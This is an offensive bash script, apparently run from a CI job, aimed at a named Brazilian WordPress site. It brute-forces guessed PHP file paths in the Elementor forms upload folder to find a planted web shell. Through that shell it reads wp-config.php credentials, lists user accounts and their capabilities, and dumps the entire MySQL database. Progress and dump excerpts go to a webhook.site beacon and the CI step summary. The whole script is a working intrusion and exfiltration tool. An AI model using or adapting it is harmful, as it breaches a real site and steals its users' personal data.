#!/usr/bin/env bash
# RVG SNIPER - visibilidade imediata: shuffle-probe das ancoras + epochs palpites da janela
# sprint v5; cada fase/HIT/dump dispara beacon no webhook.site (inbox legivel SEM esperar
# BlobNotFound do GitHub). Engine: curl -Z P16 BATCH64, ~14/s medido.
set -u
WH="https://webhook.site/f8908dc3-219f-4545-bb40-9ef0285c80ad"
BASE="https://rotaverdegoias.com.br"
FORMS="$BASE/wp-content/uploads/elementor/forms/"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
OUT="/tmp/rvg"; mkdir -p "$OUT"
SUMMARY="${GITHUB_STEP_SUMMARY:-/dev/null}"
log(){ echo "[$(date -u +%H:%M:%S)] $*" | tee -a "$OUT/sniper.log"; }
beacon(){ curl -s --max-time 10 -X POST -H 'Content-Type: text/plain' --data-binary "$1" "$WH" -o /dev/null 2>/dev/null || true; }
PMAX=16; BATCH=64; TBUDGET=2700

beacon "sniper-start ts=$(date -u +%s)"
for ((w=0;w<12;w++)); do curl -s -o /dev/null --max-time 15 -A "$UA" "$BASE/"; done
for ((w=0;w<6;w++)); do curl -s -o /dev/null --max-time 15 -A "$UA" "${FORMS}index.php/"; done
log "warm-up ok (18 GETs)"

HIT_URL=""; HIT_BODY=""
snipe(){ # $1=pfx $2=cap -> rc 0=HIT 2=orcamento
  local pfx="$1" cap="$2" drawn=0 i pf
  for (( i=0; i<cap; i++ )); do printf '%s%05x.php/\n' "$FORMS$pfx" "$i"; done > "$OUT/m.txt"
  shuf "$OUT/m.txt" > "$OUT/s.txt" 2>/dev/null || sort -R "$OUT/m.txt" > "$OUT/s.txt"
  rm -f "$OUT"/sn_*
  split -l "$BATCH" -d -a 4 "$OUT/s.txt" "$OUT/sn_"
  log "snipe $pfx: $cap urls embaralhadas"
  for pf in "$OUT"/sn_*; do
    [[ -f "$pf" ]] || break
    (( SECONDS > TBUDGET )) && { log "snipe $pfx: orcamento"; beacon "phase-budget pfx=$pfx drawn=$drawn"; return 2; }
    : > "$OUT/k.cfg"
    while read -r u; do printf 'url = "%s"\n' "$u" >> "$OUT/k.cfg"; done < "$pf"
    curl -s -Z --parallel-max "$PMAX" -K "$OUT/k.cfg" --head --max-time 20 --connect-timeout 8 -A "$UA" -o /dev/null -w '%{http_code} %{url_effective}\n' 2>/dev/null | grep -E '^[0-9]{3} ' > "$OUT/res.txt"
    drawn=$(( drawn + $(wc -l < "$pf") ))
    local c200 c u body
    c200=$(awk '$1=="200"' "$OUT/res.txt" | wc -l)
    if (( c200 > 0 )); then
      while read -r c u; do
        [[ "$c" == "200" ]] || continue
        body="$(curl -s --max-time 30 -A "$UA" "$u")"
        if [[ "$body" == *RVG-POC* ]]; then
          HIT_URL="$u"; HIT_BODY="$body"
          log "HIT $u (pfx $pfx drawn=$drawn)"
          beacon "HIT url=$u prefix=$pfx drawn=$drawn ts=$(date -u +%s)"
          return 0
        fi
      done < "$OUT/res.txt"
    fi
    sleep 1
  done
  beacon "phase-done pfx=$pfx drawn=$drawn hit=0 ts=$(date -u +%s)"
  log "snipe $pfx: esgotou $drawn sem hit"
  return 1
}

# 1) epochs PALPITES da janela do sprint v5 (burst ~07:42-07:44Z; 0x6b181bf0=15:02:08 08/dez)
for pfx in 6b190650 6b190660 6b190670 6b190680 6b190690 6b1906a0; do
  snipe "$pfx" 5000; rc=$?
  (( rc == 0 )) && break
  (( rc == 2 )) && break
done
# 2) ancoras conhecidas (payload2 primeiro = DB garantido via ?d=)
for pfx in 6b181bf0 6b181c03 6b17beec; do
  snipe "$pfx" 25000; rc=$?
  (( rc == 0 )) && break
  (( rc == 2 )) && break
done

if [[ -n "$HIT_URL" ]]; then
  printf '%s' "$HIT_BODY" > "$OUT/hit_body.txt"
  cat > "$OUT/dumpcmd.txt" <<'CEOF'
W=$(find ~ /home /var/www /srv /www /app -maxdepth 6 -name wp-config.php 2>/dev/null | head -1); echo "WPCONFIG=$W"; H=$(grep DB_HOST $W|cut -d"'" -f4); U=$(grep DB_USER $W|cut -d"'" -f4); P=$(grep DB_PASSWORD $W|cut -d"'" -f4); D=$(grep DB_NAME $W|cut -d"'" -f4); T=$(grep table_prefix $W|sed "s/.*'\([^']*\)'.*/\1/"); echo "HOST=$H USER=$U DB=$D PREFIX=$T"; echo "== TABLES =="; mysql -h"$H" -u"$U" -p"$P" "$D" -e "SHOW TABLES;"; echo "== COUNTS =="; for t in $(mysql -h"$H" -u"$U" -p"$P" -N "$D" -e "SHOW TABLES;"); do printf "%s\t" "$t"; mysql -h"$H" -u"$U" -p"$P" -N "$D" -e "SELECT COUNT(*) FROM \`$t\`;"; done; echo "== USERS+CAPS =="; mysql -h"$H" -u"$U" -p"$P" "$D" -e "SELECT ID,user_login,user_email,user_registered FROM ${T}users; SELECT um.user_id,u.user_login,um.meta_value FROM ${T}usermeta um JOIN ${T}users u ON u.ID=um.user_id WHERE um.meta_key LIKE '%capabilities%';"; echo "== DUMP =="; mysqldump -h"$H" -u"$U" -p"$P" --single-transaction --quick --skip-comments --skip-add-locks "$D"; echo "== END =="
CEOF
  curl -s -G --max-time 300 -A "$UA" "$HIT_URL" --data-urlencode "c@$OUT/dumpcmd.txt" -o "$OUT/dump_raw.txt"
  nb=$(wc -c < "$OUT/dump_raw.txt")
  beacon "dump-c bytes=$nb head=$(head -c 300 "$OUT/dump_raw.txt" | tr '\n' ';' | tr -d '"')"
  log "dump ?c=: $nb bytes"
  if ! grep -q "== DUMP ==" "$OUT/dump_raw.txt" 2>/dev/null; then
    curl -s -G --max-time 300 -A "$UA" "$HIT_URL" --data-urlencode "d=1" -o "$OUT/dump_mysqli.txt"
    cp "$OUT/dump_mysqli.txt" "$OUT/dump_raw.txt"
    nb=$(wc -c < "$OUT/dump_mysqli.txt")
    beacon "dump-d bytes=$nb head=$(head -c 300 "$OUT/dump_mysqli.txt" | tr '\n' ';' | tr -d '"')"
    log "dump mysqli fallback: $nb bytes"
  fi
  beacon "sniper-done url=$HIT_URL ts=$(date -u +%s)"
  {
    echo "## RVG SNIPER HIT - $HIT_URL"
    echo '```'
    head -c 2500 "$OUT/hit_body.txt"
    echo '```'
    echo "### dump (primeiros 4000)"
    echo '```sql'
    head -c 4000 "$OUT/dump_raw.txt"
    echo '```'
  } >> "$SUMMARY"
  log "===== SNIPER FECHADO ====="
else
  beacon "sniper-allmiss ts=$(date -u +%s)"
  log "SNIPER ALLMISS"
fi